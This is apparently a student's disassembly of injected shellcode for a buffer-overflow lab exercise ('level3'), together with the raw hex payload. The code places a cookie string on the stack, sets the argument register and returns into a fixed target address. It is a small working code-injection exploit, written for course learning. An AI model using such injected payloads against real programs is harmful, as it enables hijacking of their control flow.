
level3.o:     file format elf64-x86-64


Disassembly of section .text:

0000000000000000 <.text>:
   0:	48 bf 35 39 62 39 39 	movabs $0x6166373939623935,%rdi
   7:	37 66 61 
   a:	48 8d 84 24 77 ff ff 	lea    -0x89(%rsp),%rax
  11:	ff 
  12:	48 89 38             	mov    %rdi,(%rax)
  15:	48 89 c7             	mov    %rax,%rdi
  18:	68 fa 18 40 00       	push   $0x4018fa
  1d:	c3                   	ret

48 bf 35 39 62 39 39 37 66 61 48 8d 84 24 77 ff ff ff 48 89 38 48 89 c7 68 fa 18 40 00 c3
